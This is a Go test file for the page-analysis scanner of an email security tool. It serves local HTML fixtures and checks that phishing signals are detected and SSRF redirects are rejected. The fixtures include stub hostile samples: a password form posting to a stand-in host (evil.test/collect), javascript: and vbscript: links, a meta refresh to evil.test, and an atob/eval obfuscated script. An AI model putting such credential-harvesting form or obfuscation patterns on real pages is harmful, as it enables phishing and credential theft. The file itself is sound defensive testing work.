package scanners

import (
	"context"
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"strings"
	"sync/atomic"
	"testing"
	"time"

	"github.com/izm1chael/mailhook/config"
	"github.com/izm1chael/mailhook/pipeline"
)

func testPageAnalysisConfig() *config.Config {
	return &config.Config{
		PageAnalysisEnabled:           true,
		PageAnalysisMaxURLs:           3,
		PageAnalysisTimeout:           5 * time.Second,
		PageAnalysisMaxBytes:          2 << 20,
		PageAnalysisAllowPrivateHosts: []string{"127.0.0.1"},
		ProtectedDomains:              []string{"example.com"},
	}
}

func newPageAnalysisScanner(t *testing.T, cfg *config.Config) *PageAnalysis {
	t.Helper()
	return NewPageAnalysis(cfg, newTestLogger())
}

func pageHTTPServer(t *testing.T, html string) *httptest.Server {
	t.Helper()
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "text/html; charset=utf-8")
		_, _ = w.Write([]byte(html))
	}))
	t.Cleanup(srv.Close)
	return srv
}

func pageSignals(t *testing.T, res pipeline.ScanResult) map[string]string {
	t.Helper()
	signals := make(map[string]string)
	if len(res.Matches) == 0 {
		return signals
	}
	var parsed []PageSignal
	if err := json.Unmarshal(res.Matches, &parsed); err != nil {
		t.Fatalf("matches are not []PageSignal: %v (%s)", err, res.Matches)
	}
	for _, signal := range parsed {
		if signal.Token == "" {
			t.Fatalf("signal with empty token: %+v", signal)
		}
		signals[signal.Token] = signal.Detail
	}
	return signals
}

func TestPageAnalysis_DisabledByDefault(t *testing.T) {
	s := newPageAnalysisScanner(t, &config.Config{})
	if s.IsEnabled() {
		t.Fatal("page analysis must be disabled by default")
	}
	res := s.Scan(context.Background(), &pipeline.Email{URLs: []string{"http://example.com/"}})
	if res.Verdict != "skip" {
		t.Fatalf("Verdict = %q, want skip", res.Verdict)
	}
}

func TestPageAnalysis_NoURLs(t *testing.T) {
	s := newPageAnalysisScanner(t, testPageAnalysisConfig())
	res := s.Scan(context.Background(), &pipeline.Email{})
	if res.Verdict != "clean" {
		t.Fatalf("Verdict = %q, want clean", res.Verdict)
	}
}

func TestPageAnalysis_CleanPage(t *testing.T) {
	var method, userAgent, cookie string
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		method, userAgent, cookie = r.Method, r.Header.Get("User-Agent"), r.Header.Get("Cookie")
		w.Header().Set("Content-Type", "text/html; charset=utf-8")
		_, _ = w.Write([]byte(`<!doctype html><html><head><title>Welcome</title></head>
<body><h1>Hello</h1><a href="/next">Next</a></body></html>`))
	}))
	t.Cleanup(srv.Close)

	s := newPageAnalysisScanner(t, testPageAnalysisConfig())
	res := s.Scan(context.Background(), &pipeline.Email{URLs: []string{srv.URL + "/"}})

	if res.Verdict != "clean" {
		t.Fatalf("Verdict = %q, want clean (%s)", res.Verdict, res.Detail)
	}
	if len(pageSignals(t, res)) != 0 {
		t.Fatalf("clean page produced signals: %s", res.Matches)
	}
	if method != http.MethodGet {
		t.Errorf("method = %q, want GET", method)
	}
	if userAgent != pageAnalysisUserAgent {
		t.Errorf("User-Agent = %q, want %q", userAgent, pageAnalysisUserAgent)
	}
	if cookie != "" {
		t.Errorf("Cookie = %q, want no cookies", cookie)
	}
}

func TestPageAnalysis_CredentialFormOnLookalikeDomain(t *testing.T) {
	srv := pageHTTPServer(t, `<html><head><title>Example Bank - Sign in</title></head><body>
<form action="/login" method="post"><input type="text" name="user">
<input type="password" name="pass"></form></body></html>`)

	s := newPageAnalysisScanner(t, testPageAnalysisConfig())
	res := s.Scan(context.Background(), &pipeline.Email{URLs: []string{srv.URL + "/"}})
	signals := pageSignals(t, res)

	if signals["page_password_form"] == "" {
		t.Errorf("missing page_password_form: %v", signals)
	}
	if signals["page_brand_impersonation"] == "" {
		t.Errorf("missing page_brand_impersonation: %v", signals)
	}
	if res.Verdict != "malicious" {
		t.Fatalf("Verdict = %q, want malicious (credential form on lookalike)", res.Verdict)
	}
}

func TestPageAnalysis_CrossDomainFormAction(t *testing.T) {
	srv := pageHTTPServer(t, `<html><body>
<form action="https://evil.test/collect" method="post">
<input type="password" name="pass"></form></body></html>`)

	s := newPageAnalysisScanner(t, testPageAnalysisConfig())
	res := s.Scan(context.Background(), &pipeline.Email{URLs: []string{srv.URL + "/"}})
	signals := pageSignals(t, res)

	if signals["page_cross_domain_form_action"] == "" {
		t.Errorf("missing page_cross_domain_form_action: %v", signals)
	}
	if res.Verdict != "suspicious" {
		t.Fatalf("Verdict = %q, want suspicious (%s)", res.Verdict, res.Matches)
	}
}

func TestPageAnalysis_FormActionToIP(t *testing.T) {
	srv := pageHTTPServer(t, `<html><body><form action="http://192.0.2.10/collect"></form></body></html>`)

	s := newPageAnalysisScanner(t, testPageAnalysisConfig())
	res := s.Scan(context.Background(), &pipeline.Email{URLs: []string{srv.URL + "/"}})
	if pageSignals(t, res)["page_cross_domain_form_action"] == "" {
		t.Errorf("IP-literal form action not flagged: %s", res.Matches)
	}
}

func TestPageAnalysis_HiddenIframe(t *testing.T) {
	srv := pageHTTPServer(t, `<html><body>
<iframe src="https://tracker.test/pixel" style="display:none"></iframe>
<object data="https://cdn.test/x.swf"></object></body></html>`)

	s := newPageAnalysisScanner(t, testPageAnalysisConfig())
	res := s.Scan(context.Background(), &pipeline.Email{URLs: []string{srv.URL + "/"}})
	signals := pageSignals(t, res)

	if signals["page_hidden_iframe"] == "" {
		t.Errorf("missing page_hidden_iframe: %v", signals)
	}
	// One strong signal alone must not quarantine.
	if res.Verdict != "clean" {
		t.Fatalf("Verdict = %q, want clean for a single strong signal", res.Verdict)
	}
}

func TestPageAnalysis_ActiveContentLinks(t *testing.T) {
	srv := pageHTTPServer(t, `<html><body>
<a href="javascript:alert(1)">a</a>
<a href="vbscript:msgbox(1)">b</a>
<a href="data:text/plain;base64,SGk=">c</a>
<a href="data:application/pdf;base64,AAAA">d</a>
<a href="https://example.com/ok">e</a>
</body></html>`)

	s := newPageAnalysisScanner(t, testPageAnalysisConfig())
	res := s.Scan(context.Background(), &pipeline.Email{URLs: []string{srv.URL + "/"}})
	detail := pageSignals(t, res)["page_js_links"]
	if detail == "" {
		t.Fatalf("active-content links not flagged: %s", res.Matches)
	}
	if !strings.Contains(detail, "4") {
		t.Fatalf("page_js_links = %q, want 4 active-content links", detail)
	}
}

func TestPageAnalysis_MetaRefresh(t *testing.T) {
	srv := pageHTTPServer(t, `<html><head>
<meta http-equiv="Refresh" content="0; url=https://evil.test/"></head><body>go</body></html>`)

	s := newPageAnalysisScanner(t, testPageAnalysisConfig())
	res := s.Scan(context.Background(), &pipeline.Email{URLs: []string{srv.URL + "/"}})
	if pageSignals(t, res)["page_meta_refresh"] == "" {
		t.Errorf("missing page_meta_refresh: %s", res.Matches)
	}
	if res.Verdict != "clean" {
		t.Fatalf("Verdict = %q, want clean for a single weak signal", res.Verdict)
	}
}

func TestPageAnalysis_ObfuscatedJS(t *testing.T) {
	srv := pageHTTPServer(t, `<html><body><script>
var p = atob("ZXZhbCh4KQ=="); eval(p);
</script></body></html>`)

	s := newPageAnalysisScanner(t, testPageAnalysisConfig())
	res := s.Scan(context.Background(), &pipeline.Email{URLs: []string{srv.URL + "/"}})
	if pageSignals(t, res)["page_obfuscated_js"] == "" {
		t.Errorf("missing page_obfuscated_js: %s", res.Matches)
	}
}

func TestPageAnalysis_LoginOverHTTP(t *testing.T) {
	srv := pageHTTPServer(t, `<html><body><form action="/login">
<input type="password" name="pass"></form></body></html>`)

	s := newPageAnalysisScanner(t, testPageAnalysisConfig())
	res := s.Scan(context.Background(), &pipeline.Email{URLs: []string{srv.URL + "/"}})
	signals := pageSignals(t, res)

	if signals["page_login_over_http"] == "" {
		t.Errorf("missing page_login_over_http: %v", signals)
	}
	if res.Verdict != "suspicious" {
		t.Fatalf("Verdict = %q, want suspicious (%s)", res.Verdict, res.Matches)
	}
}

func TestPageAnalysis_BrandImpersonation(t *testing.T) {
	srv := pageHTTPServer(t, `<html><head><title>Example Support Center</title></head>
<body><p>Your Example account needs attention.</p></body></html>`)

	s := newPageAnalysisScanner(t, testPageAnalysisConfig())
	res := s.Scan(context.Background(), &pipeline.Email{URLs: []string{srv.URL + "/"}})
	if pageSignals(t, res)["page_brand_impersonation"] == "" {
		t.Errorf("missing page_brand_impersonation: %s", res.Matches)
	}
	// A brand mention alone is common on the real brand's site and stays clean.
	if res.Verdict != "clean" {
		t.Fatalf("Verdict = %q, want clean for a single brand signal", res.Verdict)
	}
}

func TestPageAnalysis_AuthorisedBrandDomain(t *testing.T) {
	// The protected domain itself is not impersonation. Organizational domain
	// matching is exercised through a host under example.com.
	if !domainMatches(organizationalDomain("login.example.com"), "example.com") {
		t.Fatal("organizational domain helper does not authorise example.com subdomains")
	}
}

func TestPageAnalysis_HiddenFormFields(t *testing.T) {
	srv := pageHTTPServer(t, `<html><body><form action="/x">
<input type="hidden" name="redirect" value="https://evil.test">
<input type="hidden" name="token" value="1"></form></body></html>`)

	s := newPageAnalysisScanner(t, testPageAnalysisConfig())
	res := s.Scan(context.Background(), &pipeline.Email{URLs: []string{srv.URL + "/"}})
	if pageSignals(t, res)["page_hidden_form_fields"] == "" {
		t.Errorf("missing page_hidden_form_fields: %s", res.Matches)
	}
}

func TestPageAnalysis_ExcessiveHiddenElements(t *testing.T) {
	var b strings.Builder
	b.WriteString("<html><body>")
	for i := 0; i < 60; i++ {
		b.WriteString(`<div style="display:none">x</div>`)
	}
	b.WriteString("</body></html>")
	srv := pageHTTPServer(t, b.String())

	s := newPageAnalysisScanner(t, testPageAnalysisConfig())
	res := s.Scan(context.Background(), &pipeline.Email{URLs: []string{srv.URL + "/"}})
	if pageSignals(t, res)["page_excessive_hidden"] == "" {
		t.Errorf("missing page_excessive_hidden: %s", res.Matches)
	}
}

func TestPageAnalysis_RedirectChainRevalidated(t *testing.T) {
	var finalHits atomic.Int32
	final := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		finalHits.Add(1)
		w.Header().Set("Content-Type", "text/html")
		_, _ = w.Write([]byte(`<html><body><form action="/login"><input type="password"></form></body></html>`))
	}))
	t.Cleanup(final.Close)

	middle := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		http.Redirect(w, r, final.URL+"/final", http.StatusFound)
	}))
	t.Cleanup(middle.Close)

	entry := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		http.Redirect(w, r, middle.URL+"/middle", http.StatusMovedPermanently)
	}))
	t.Cleanup(entry.Close)

	s := newPageAnalysisScanner(t, testPageAnalysisConfig())
	budget := int64(1 << 20)
	finalURL, body, err := s.fetchPage(context.Background(), s.client, entry.URL+"/start", 1<<20, &budget)
	if err != nil {
		t.Fatalf("fetchPage: %v", err)
	}
	if !strings.HasSuffix(finalURL.Path, "/final") {
		t.Errorf("final URL path = %q, want /final", finalURL.Path)
	}
	if !strings.Contains(string(body), "password") {
		t.Errorf("final body not returned: %q", body)
	}
	if finalHits.Load() != 1 {
		t.Errorf("final server hits = %d, want 1", finalHits.Load())
	}

	res := s.Scan(context.Background(), &pipeline.Email{URLs: []string{entry.URL + "/start"}})
	if pageSignals(t, res)["page_password_form"] == "" {
		t.Errorf("redirected page not analysed: %s", res.Matches)
	}
}

func TestPageAnalysis_RedirectToBlockedHost(t *testing.T) {
	entry := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		http.Redirect(w, r, "http://127.0.0.2:9/secret", http.StatusFound)
	}))
	t.Cleanup(entry.Close)

	s := newPageAnalysisScanner(t, testPageAnalysisConfig())
	res := s.Scan(context.Background(), &pipeline.Email{URLs: []string{entry.URL + "/start"}})
	if res.Verdict != "skip" || res.Detail != "no pages fetched" {
		t.Fatalf("Verdict = %q (%s), want skip/no pages fetched", res.Verdict, res.Detail)
	}

	budget := int64(1 << 20)
	_, _, err := s.fetchPage(context.Background(), s.client, entry.URL+"/start", 1<<20, &budget)
	if err == nil || !strings.Contains(err.Error(), "ssrf") {
		t.Fatalf("fetchPage err = %v, want SSRF rejection of redirect target", err)
	}
}

func TestPageAnalysis_SizeCap(t *testing.T) {
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "text/html")
		_, _ = w.Write([]byte(strings.Repeat("a", 8192)))
	}))
	t.Cleanup(srv.Close)

	s := newPageAnalysisScanner(t, testPageAnalysisConfig())
	budget := int64(1 << 20)
	_, body, err := s.fetchPage(context.Background(), s.client, srv.URL, 1024, &budget)
	if err != nil {
		t.Fatalf("fetchPage: %v", err)
	}
	if len(body) != 1024 {
		t.Fatalf("body length = %d, want 1024 (size cap)", len(body))
	}
}

func TestPageAnalysis_Timeout(t *testing.T) {
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		select {
		case <-r.Context().Done():
		case <-time.After(5 * time.Second):
		}
	}))
	t.Cleanup(srv.Close)

	cfg := testPageAnalysisConfig()
	cfg.PageAnalysisTimeout = 100 * time.Millisecond
	s := newPageAnalysisScanner(t, cfg)

	start := time.Now()
	res := s.Scan(context.Background(), &pipeline.Email{URLs: []string{srv.URL + "/slow"}})
	if elapsed := time.Since(start); elapsed > 2*time.Second {
		t.Fatalf("Scan took %v, want the 100ms timeout to apply", elapsed)
	}
	if res.Verdict != "skip" {
		t.Fatalf("Verdict = %q, want skip after timeout", res.Verdict)
	}
}

func TestPageAnalysis_MaxURLs(t *testing.T) {
	var hits atomic.Int32
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		hits.Add(1)
		w.Header().Set("Content-Type", "text/html")
		_, _ = w.Write([]byte("<html><body>ok</body></html>"))
	}))
	t.Cleanup(srv.Close)

	cfg := testPageAnalysisConfig()
	cfg.PageAnalysisMaxURLs = 2
	s := newPageAnalysisScanner(t, cfg)
	email := &pipeline.Email{URLs: []string{
		srv.URL + "/1", srv.URL + "/2", srv.URL + "/3", srv.URL + "/4",
	}}
	if res := s.Scan(context.Background(), email); res.Verdict != "clean" {
		t.Fatalf("Verdict = %q, want clean", res.Verdict)
	}
	if got := hits.Load(); got != 2 {
		t.Fatalf("server hits = %d, want 2 (max URLs)", got)
	}
}

func TestPageAnalysis_SkipsSchemesAndDuplicates(t *testing.T) {
	var hits atomic.Int32
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		hits.Add(1)
		w.Header().Set("Content-Type", "text/html")
		_, _ = w.Write([]byte("<html><body>ok</body></html>"))
	}))
	t.Cleanup(srv.Close)

	s := newPageAnalysisScanner(t, testPageAnalysisConfig())
	email := &pipeline.Email{URLs: []string{
		"mailto:security@example.com",
		"javascript:alert(1)",
		"data:text/html,<b>x</b>",
		srv.URL + "/a",
		srv.URL + "/a",
	}}
	s.Scan(context.Background(), email)
	if got := hits.Load(); got != 1 {
		t.Fatalf("server hits = %d, want 1 (dedupe + scheme filter)", got)
	}
}

func TestPageAnalysis_ContentTypeRejected(t *testing.T) {
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		_, _ = w.Write([]byte(`{"not":"html"}`))
	}))
	t.Cleanup(srv.Close)

	s := newPageAnalysisScanner(t, testPageAnalysisConfig())
	res := s.Scan(context.Background(), &pipeline.Email{URLs: []string{srv.URL}})
	if res.Verdict != "skip" || res.Detail != "no pages fetched" {
		t.Fatalf("Verdict = %q (%s), want skip/no pages fetched", res.Verdict, res.Detail)
	}
}
